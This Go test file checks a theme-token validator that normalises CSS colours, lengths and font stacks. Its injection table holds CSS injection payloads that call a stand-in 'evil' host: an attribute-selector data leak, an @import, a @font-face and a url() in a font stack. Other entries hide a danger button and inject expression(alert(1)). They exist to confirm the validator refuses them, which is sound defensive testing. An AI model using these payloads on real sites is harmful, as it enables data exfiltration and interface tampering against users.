// Copyright 2026 Agentum Cloud, LLC
// SPDX-License-Identifier: Apache-2.0

package theme

import (
	"reflect"
	"strings"
	"testing"
)

type tokenCase struct {
	name, group, key, in, want string // want is the normalised value; empty means refused
}

func runTokenCases(t *testing.T, cases []tokenCase, fonts ...string) {
	t.Helper()
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got, err := CheckToken(c.group, c.key, c.in, fonts...)
			if c.want == "" {
				if err == nil {
					t.Fatalf("CheckToken(%s, %s, %q) = %q, want a refusal", c.group, c.key, c.in, got)
				}
				if got != "" {
					t.Errorf("a refusal returned the value %q", got)
				}
				if err.Error() == "" {
					t.Error("a refusal with no reason")
				}
				return
			}
			if err != nil {
				t.Fatalf("CheckToken(%s, %s, %q) refused: %v", c.group, c.key, c.in, err)
			}
			if got != c.want {
				t.Fatalf("CheckToken(%s, %s, %q) = %q, want %q", c.group, c.key, c.in, got, c.want)
			}
		})
	}
}

// The colours, lengths and fonts of the cases are the forms 40 community themes of the shadcn kind really hold (hex without a hash, bare HSL
// triples, a cut oklch, `transparent`, `.5rem`, long font stacks).
func TestColours(t *testing.T) {
	t.Parallel()
	runTokenCases(t, []tokenCase{
		{"hex six", "light", "primary", "#aff33e", "#aff33e"},
		{"hex upper case", "light", "primary", "#AFF33E", "#aff33e"},
		{"hex three expands", "light", "primary", "#FFF", "#ffffff"},
		{"hex four expands", "light", "border", "#abcd", "#aabbccdd"},
		{"hex eight", "light", "border", "#11223344", "#11223344"},
		{"hex without hash", "light", "background", "F7F6F2", "#f7f6f2"},
		{"hex of a theme", "dark", "ring", "#6a8dd8", "#6a8dd8"},
		{"hsl modern", "light", "primary", "hsl(82.54 88.29% 59.80%)", "hsl(82.54 88.29% 59.8%)"},
		{"hsl modern 2", "dark", "primary", "hsl(220.9 58.5% 63.1%)", "hsl(220.9 58.5% 63.1%)"},
		{"hsl commas", "light", "primary", "hsl(220, 14%, 96%)", "hsl(220 14% 96%)"},
		{"hsl alpha", "light", "border", "hsl(220 14% 96% / 50%)", "hsl(220 14% 96% / 0.5)"},
		{"bare hsl triple", "light", "shadow-color", "220.9 58.5% 63.1%", "hsl(220.9 58.5% 63.1%)"},
		{"bare hsl triple with commas", "light", "shadow-color", "0, 0%, 0%", "hsl(0 0% 0%)"},
		{"bare triple of zeros", "light", "shadow-color", "0 0 0", "hsl(0 0% 0%)"},
		{"oklch", "dark", "destructive", "oklch(0.704 0.191 22.216)", "oklch(0.704 0.191 22.216)"},
		{"oklch grey", "dark", "destructive-foreground", "oklch(0.985 0 0)", "oklch(0.985 0 0)"},
		{"oklch upper case", "dark", "primary", "OKLCH(0.985 0 0)", "oklch(0.985 0 0)"},
		{"oklch percent and deg", "dark", "primary", "oklch(50% 0.1 250deg)", "oklch(0.5 0.1 250)"},
		{"oklch alpha", "dark", "border", "oklch(0.5 0.1 250 / 50%)", "oklch(0.5 0.1 250 / 0.5)"},
		{"rgb", "light", "primary", "rgb(255 0 0)", "rgb(255 0 0)"},
		{"rgb percent", "light", "primary", "rgb(100%, 0%, 0%)", "rgb(255 0 0)"},
		{"rgba legacy", "light", "border", "rgba(0,0,0,0.5)", "rgb(0 0 0 / 0.5)"},
		{"surrounding space", "light", "primary", "  #abc  ", "#aabbcc"},

		{"transparent", "light", "shadow-color", "transparent", "#00000000"},
		{"transparent in upper case", "dark", "border", "TRANSPARENT", "#00000000"},
		{"transparent on a ground", "light", "card", "transparent", ""},
		// a colour outside sRGB is measured clipped and drawn by a browser with less chroma: the two differ, so it is refused
		{"oklch out of gamut: pale pink", "light", "foreground", "oklch(0.9 0.4 30)", ""},
		{"oklch out of gamut: lilac", "light", "foreground", "oklch(0.85 0.4 330)", ""},
		{"oklch out of gamut: green", "dark", "chart-1", "oklch(0.7 0.4 150)", ""},
		{"oklch just outside, as shadcn writes it", "light", "destructive", "oklch(0.577 0.245 27.325)", "oklch(0.577 0.245 27.325)"},
		{"oklch white", "light", "background", "oklch(1 0 0)", "oklch(1 0 0)"},
		{"oklch black", "light", "foreground", "oklch(0 0 0)", "oklch(0 0 0)"},
		{"cut oklch", "light", "background", "oklch(0.97 0.001 106", ""},
		{"empty", "light", "primary", "", ""},
		{"a name", "light", "primary", "red", ""},
		{"currentcolor", "light", "primary", "currentcolor", ""},
		{"hex of five", "light", "primary", "#12345", ""},
		{"hex not hex", "light", "primary", "#gggggg", ""},
		{"oklch lightness over one", "light", "primary", "oklch(2 0 0)", ""},
		{"oklch chroma over the bound", "light", "primary", "oklch(0.5 0.9 0)", ""},
		{"oklch negative lightness", "light", "primary", "oklch(-0.1 0 0)", ""},
		{"hsl saturation over 100", "light", "primary", "hsl(0 120% 50%)", ""},
		{"rgb over 255", "light", "primary", "rgb(256 0 0)", ""},
		{"rgb mixed percent", "light", "primary", "rgb(100% 0 0)", ""},
		{"rgb two numbers", "light", "primary", "rgb(1 2)", ""},
		{"five numbers", "light", "primary", "hsl(1 2% 3% 4 5)", ""},
		{"alpha over one", "light", "primary", "oklch(0.5 0.1 250 / 2)", ""},
		{"empty alpha", "light", "primary", "oklch(0.5 0.1 250 / )", ""},
		{"two slashes", "light", "primary", "oklch(0.5 / 0.2 / 250)", ""},
		{"exponent", "light", "primary", "oklch(1e-1 0 0)", ""},
		{"infinity", "light", "primary", "oklch(Inf 0 0)", ""},
		{"hex float", "light", "primary", "oklch(0x1p-1 0 0)", ""},
		{"too long", "light", "primary", "oklch(0.5 0.1 250" + strings.Repeat(" ", 80) + ")", ""},
		{"a newline", "light", "primary", "#abc\n", "#aabbcc"}, // trimmed like any space
		{"a newline inside", "light", "primary", "oklch(0.5\n0.2 250)", ""},
		{"non ascii digit", "light", "primary", "oklch(0.5 0.２ 250)", ""},
	})
}

// Five ways to end a declaration and write a rule of one's own (a request of the same origin, an import, a font face, a rule that hides the
// danger button, a comment that swallows the rest of the file), and the first of them in its short form, go to every kind of token.
var injections = []struct{ name, value string }{
	{"1 url of the same origin", `};input[value^="s"]{background-image:url(http://evil/leak-s)}`},
	{"2 import", `};@import url(http://evil/x.css)`},
	{"3 font face", `};@font-face{src:url(http://evil/f.woff2)}body{font-family:Evil}`},
	{"4 hide the danger button", `};.danger{display:none}#prod{visibility:hidden}main::before{content:"account 12345"}`},
	{"5 comment", `oklch(0.5 0.1 250) /*`},
	{"the first example", `oklch(0.5 0.1 250);} .danger{display:none} main::before{content:"x"}`},
	{"var", `var(--x)`},
	{"calc", `calc(1px + 2px)`},
	{"url", `url(/x)`},
	{"expression", `expression(alert(1))`},
}

func TestNoInjectionPassesAnyToken(t *testing.T) {
	t.Parallel()
	groups := []struct{ group, key string }{
		{"light", "primary"}, {"dark", "background"}, {"shared", "radius"}, {"shared", "letter-spacing"},
		{"shared", "shadow-blur"}, {"shared", "shadow-opacity"}, {"shared", "font-sans"}, {"shared", "font-mono"},
	}
	for _, in := range injections {
		for _, g := range groups {
			if got, err := CheckToken(g.group, g.key, in.value); err == nil {
				t.Errorf("injection %s passed %s %s as %q", in.name, g.group, g.key, got)
			}
			// wrapped in an allowed value: the whole value must match, so an allowed head does not carry a tail
			head := map[string]string{"radius": "1rem", "letter-spacing": "0", "shadow-blur": "4px", "shadow-opacity": "0.1",
				"font-sans": "Inter", "font-mono": "monospace", "primary": "#fff", "background": "#fff"}[g.key]
			if got, err := CheckToken(g.group, g.key, head+in.value); err == nil {
				t.Errorf("injection %s after %q passed %s %s as %q", in.name, head, g.group, g.key, got)
			}
		}
		// the same through Check: a theme with the injection in one place keeps the rest and names the token
		th := Theme{Light: Tokens{"primary": in.value, "ring": "#112233"}, Shared: Tokens{"radius": "1rem"}}
		clean, probs := Check(th)
		if len(probs) != 1 || probs[0].Path != "/light/primary" || probs[0].Token != "primary" || probs[0].Reason == "" {
			t.Errorf("injection %s: problems = %+v", in.name, probs)
		}
		if !reflect.DeepEqual(clean, Theme{Light: Tokens{"ring": "#112233"}, Shared: Tokens{"radius": "1rem"}}) {
			t.Errorf("injection %s: clean theme = %+v", in.name, clean)
		}
	}
}

// A token that is a ground (the `On` of a pair of the contrast rule) takes no alpha below 1: the floor lays a translucent text over its
// ground and cannot read what shows through a translucent ground. The set is derived from the pair table, so a new pair brings its ground.
func TestAGroundTakesNoAlphaBelowOne(t *testing.T) {
	t.Parallel()
	grounds := map[string]bool{}
	for _, p := range pairs {
		grounds[p.bg] = true
	}
	for _, key := range []string{"background", "card", "popover", "secondary", "muted", "accent", "sidebar", "primary", "destructive", "sidebar-accent"} {
		if !grounds[key] {
			t.Fatalf("%s is not read as a ground by the pair table", key)
		}
	}
	translucent := []string{"#ffffff00", "#fff0", "rgb(0 0 0 / 0.02)", "rgba(0,0,0,0.5)", "hsl(0 0% 0% / 50%)", "oklch(0.5 0.1 250 / 0.99)", "transparent"}
	for key := range grounds {
		for _, group := range []string{"light", "dark"} {
			for _, v := range translucent {
				if got, err := CheckToken(group, key, v); err == nil || !strings.Contains(err.Error(), key) {
					t.Errorf("%s %s = %q: %q, %v; want a refusal that names the token", group, key, v, got, err)
				}
			}
			for in, want := range map[string]string{"#ffffffff": "#ffffffff", "rgb(0 0 0 / 1)": "rgb(0 0 0 / 1)", "#fff": "#ffffff", "oklch(0.5 0.1 250 / 100%)": "oklch(0.5 0.1 250 / 1)"} {
				if got, err := CheckToken(group, key, in); err != nil || got != want {
					t.Errorf("%s %s = %q: %q, %v; want %q", group, key, in, got, err, want)
				}
			}
		}
	}
	// what is never a ground keeps its alpha, the word `transparent` and the hex of alpha 0 alike
	for _, key := range []string{"border", "input", "ring", "chart-1", "chart-5", "sidebar-border", "sidebar-ring", "shadow-color"} {
		if grounds[key] {
			t.Fatalf("%s is read as a ground", key)
		}
		for _, v := range []string{"#ffffff00", "transparent", "rgb(0 0 0 / 0.02)"} {
			if got, err := CheckToken("light", key, v); err != nil {
				t.Errorf("light %s = %q refused: %v (%q)", key, v, err, got)
			}
		}
	}
}

func TestLengths(t *testing.T) {
	t.Parallel()
	runTokenCases(t, []tokenCase{
		{"radius leading dot", "shared", "radius", ".5rem", "0.5rem"},
		{"radius 1rem", "shared", "radius", "1rem", "1rem"},
		{"radius 1.4rem", "shared", "radius", "1.4rem", "1.4rem"},
		{"radius .375rem", "shared", "radius", ".375rem", "0.375rem"},
		{"radius 0px", "shared", "radius", "0px", "0"},
		{"radius zero", "shared", "radius", "0", "0"},
		{"radius upper limit in px", "shared", "radius", "24px", "24px"},
		{"radius em", "shared", "radius", "1.5em", "1.5em"},
		{"radius over the limit", "shared", "radius", "1.51rem", ""},
		{"radius over in px", "shared", "radius", "25px", ""},
		{"radius negative", "shared", "radius", "-0.1rem", ""},
		{"radius without unit", "shared", "radius", "5", ""},
		{"radius percent", "shared", "radius", "50%", ""},
		{"radius viewport unit", "shared", "radius", "1vh", ""},
		{"radius calc", "shared", "radius", "calc(1rem)", ""},
		{"radius two values", "shared", "radius", "1rem 2rem", ""},
		{"radius semicolon", "shared", "radius", "1rem;", ""},
		{"spacing is no token", "shared", "spacing", "0.25rem", ""},

		{"tracking 0.5px", "shared", "letter-spacing", "0.5px", "0.5px"},
		{"tracking normal", "shared", "letter-spacing", "normal", ""},
		{"tracking -0.04em", "shared", "letter-spacing", "-0.04em", ""},
		{"tracking 0.1em", "shared", "letter-spacing", "0.1em", ""},
		{"tracking -0.025em", "shared", "letter-spacing", "-0.025em", "-0.025em"},
		{"tracking 0.05em", "shared", "letter-spacing", "0.05em", "0.05em"},
		{"tracking -0.6em", "shared", "letter-spacing", "-0.6em", ""},

		{"blur 32px", "shared", "shadow-blur", "32px", "32px"},
		{"blur 400px", "shared", "shadow-blur", "400px", ""},
		{"offset -16px", "shared", "shadow-offset-x", "-16px", "-16px"},
		{"offset 17px", "shared", "shadow-offset-y", "17px", ""},
		{"spread 8px", "shared", "shadow-spread", "8px", "8px"},
		{"spread -9px", "shared", "shadow-spread", "-9px", ""},
	})
}

func TestNumbers(t *testing.T) {
	t.Parallel()
	runTokenCases(t, []tokenCase{
		{"opacity", "shared", "shadow-opacity", "0.25", "0.25"},
		{"opacity bound", "shared", "shadow-opacity", "0.5", "0.5"},
		{"opacity leading dot", "shared", "shadow-opacity", ".1", "0.1"},
		{"opacity over", "shared", "shadow-opacity", "0.6", ""},
		{"opacity negative", "shared", "shadow-opacity", "-0.1", ""},
		{"opacity percent", "shared", "shadow-opacity", "10%", ""},
		{"opacity word", "shared", "shadow-opacity", "none", ""},
	})
}

func TestFonts(t *testing.T) {
	t.Parallel()
	long := strings.Repeat("Inter, ", 40) + "sans-serif" // 290 characters: a stack has no character cap
	runTokenCases(t, []tokenCase{
		{"the shipped sans", "shared", "font-sans", "Inter, system-ui, sans-serif", "Inter, system-ui, sans-serif"},
		{"the shipped mono", "shared", "font-mono", "JetBrains Mono, ui-monospace, monospace", `"JetBrains Mono", ui-monospace, monospace`},
		{"the design system sans", "shared", "font-sans", `"Inter", ui-sans-serif, system-ui, -apple-system, "Segoe UI", Roboto, "Noto Sans", "Helvetica Neue", Arial, sans-serif`,
			`Inter, ui-sans-serif, system-ui, -apple-system, "Segoe UI", Roboto, "Noto Sans", "Helvetica Neue", Arial, sans-serif`},
		{"the design system mono", "shared", "font-mono", `"JetBrains Mono", ui-monospace, SFMono-Regular, Menlo, Consolas, "Liberation Mono", monospace`,
			`"JetBrains Mono", ui-monospace, SFMono-Regular, Menlo, Consolas, "Liberation Mono", monospace`},
		{"a local family in another case", "shared", "font-sans", "segoe ui, blinkmacsystemfont, ARIAL", `"Segoe UI", BlinkMacSystemFont, Arial`},
		{"case of a family", "shared", "font-sans", "inter, SANS-SERIF", "Inter, sans-serif"},
		{"single quotes", "shared", "font-mono", `'JetBrains Mono', monospace`, `"JetBrains Mono", monospace`},
		{"double quotes", "shared", "font-mono", `"JetBrains Mono", monospace`, `"JetBrains Mono", monospace`},
		{"a long stack of hosted families", "shared", "font-sans", long, long},
		{"generic only", "shared", "font-serif", "serif", "serif"},
		{"ui generics", "shared", "font-sans", "ui-sans-serif, ui-rounded", "ui-sans-serif, ui-rounded"},

		{"not hosted", "shared", "font-sans", "Outfit, sans-serif", ""},
		{"not hosted two words", "shared", "font-sans", "Plus Jakarta Sans, sans-serif", ""},
		{"a system font outside the list", "shared", "font-sans", "Inter, Segoe UI, Comic Sans MS, sans-serif", ""},
		{"a family beside the local ones", "shared", "font-sans", "Roboto, Poppins, sans-serif", ""},
		{"another system font", "shared", "font-mono", "Monaco, monospace", ""},
		{"a quoted keyword", "shared", "font-sans", `"-apple-system", Arial`, ""},
		{"a hyphen at the start of a name", "shared", "font-sans", "-evil, Arial", ""},
		{"georgia", "shared", "font-serif", "Georgia, serif", ""},
		{"mono of tweakcn", "shared", "font-mono", `ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, "Liberation Mono", "Courier New", monospace`, ""},
		{"empty stack", "shared", "font-sans", "", ""},
		{"empty family", "shared", "font-sans", "Inter,,serif", ""},
		{"trailing comma", "shared", "font-sans", "Inter,", ""},
		{"open quote", "shared", "font-sans", `"Inter, serif`, ""},
		{"quote inside", "shared", "font-sans", `"In"ter", serif`, ""},
		{"quoted generic is a name", "shared", "font-sans", `"sans-serif"`, ""},
		{"semicolon", "shared", "font-sans", "Inter; color: red", ""},
		{"brace", "shared", "font-sans", "Inter } body {display:none}", ""},
		{"url", "shared", "font-sans", "Inter, url(http://evil/f.woff2)", ""},
		{"a family of 41 characters", "shared", "font-sans", strings.Repeat("a", 41), ""},
		{"inherit", "shared", "font-sans", "inherit", ""},
		{"non ascii", "shared", "font-sans", "Intér", ""},
	})
	t.Run("a family the application hosts", func(t *testing.T) {
		runTokenCases(t, []tokenCase{
			{"extra hosted", "shared", "font-sans", "Outfit, Inter, sans-serif", "Outfit, Inter, sans-serif"},
			{"extra with a space", "shared", "font-sans", "plus jakarta sans, serif", `"Plus Jakarta Sans", serif`},
			{"still refuses another", "shared", "font-sans", "Poppins, serif", ""},
			// a name that is no CSS identifier is written in quotes, one that is stays bare
			{"a digit at the start is quoted", "shared", "font-sans", "1abc, serif", `"1abc", serif`},
			{"a digit at the start, quoted by the client", "shared", "font-sans", `'1abc'`, `"1abc"`},
			{"a digit later is bare", "shared", "font-sans", "Exo2, serif", "Exo2, serif"},
			{"a hyphen inside is bare", "shared", "font-sans", "Fira-Code", "Fira-Code"},
			{"digits and a space", "shared", "font-sans", "2 Fast", `"2 Fast"`},
		}, "Outfit", "Plus Jakarta Sans", `bad";}`, "1abc", "Exo2", "Fira-Code", "2 Fast")
	})
	t.Run("the reason names the family", func(t *testing.T) {
		_, err := CheckToken("shared", "font-sans", "Inter, Poppins, serif")
		if err == nil || !strings.Contains(err.Error(), "Poppins") {
			t.Fatalf("err = %v, want the family named", err)
		}
	})
}

func TestCheckFont(t *testing.T) {
	t.Parallel()
	for _, ok := range []string{"Outfit", "Plus Jakarta Sans", "1abc", "Fira-Code", "a", strings.Repeat("a", 40)} {
		if err := CheckFont(ok); err != nil {
			t.Errorf("CheckFont(%q): %v", ok, err)
		}
	}
	for _, bad := range []string{"", " ", "Outfit ", " Outfit", "Plus  Jakarta", "-Evil", `a"b`, "a;b", "a}b", "Intér", "a\tb", strings.Repeat("a", 41)} {
		if err := CheckFont(bad); err == nil {
			t.Errorf("CheckFont(%q) passed", bad)
		}
	}
}

func TestTheKeysOfEachGroup(t *testing.T) {
	t.Parallel()
	runTokenCases(t, []tokenCase{
		{"a colour in light", "light", "ring", "#112233", "#112233"},
		{"a colour in dark", "dark", "chart-5", "#112233", "#112233"},
		{"a colour in shared", "shared", "primary", "#112233", ""},
		{"a length in a mode", "light", "radius", "1rem", ""},
		{"a font in a mode", "dark", "font-sans", "Inter", ""},
		{"an unknown key", "light", "evil", "#112233", ""},
		{"an unknown group", "mid", "primary", "#112233", ""},
		{"a css custom property name", "light", "--primary", "#112233", ""},
	})
}

func TestCheckNamesEveryRefusalAndKeepsTheRest(t *testing.T) {
	t.Parallel()
	in := Theme{
		Light:  Tokens{"primary": "F7F6F2", "ring": "red", "nope": "#fff"},
		Dark:   Tokens{"primary": "oklch(0.5 0.1 250)"},
		Shared: Tokens{"radius": ".5rem", "font-sans": "Poppins", "primary": "#fff"},
	}
	got, probs := Check(in)
	want := Theme{
		Light:  Tokens{"primary": "#f7f6f2"},
		Dark:   Tokens{"primary": "oklch(0.5 0.1 250)"},
		Shared: Tokens{"radius": "0.5rem"},
	}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("clean = %+v, want %+v", got, want)
	}
	paths := map[string]string{}
	for _, p := range probs {
		paths[p.Path] = p.Token
		if p.Reason == "" {
			t.Errorf("%s: no reason", p.Path)
		}
	}
	wantPaths := map[string]string{"/light/ring": "ring", "/light/nope": "nope", "/shared/font-sans": "font-sans", "/shared/primary": "primary"}
	if !reflect.DeepEqual(paths, wantPaths) {
		t.Errorf("problems at %v, want %v", paths, wantPaths)
	}
	for i := 1; i < len(probs); i++ {
		if probs[i-1].Path > probs[i].Path {
			t.Errorf("problems are not sorted by path: %q before %q", probs[i-1].Path, probs[i].Path)
		}
	}
}

// What z0 ships passes its own grammar and comes back unchanged.
func TestThePresetsPassTheirOwnGrammar(t *testing.T) {
	t.Parallel()
	for _, name := range Presets() {
		p, _ := Preset(name)
		got, probs := Check(p)
		if len(probs) != 0 {
			t.Errorf("%s: %+v", name, probs)
		}
		if !reflect.DeepEqual(got, p) {
			t.Errorf("%s: Check changed the preset", name)
		}
	}
}
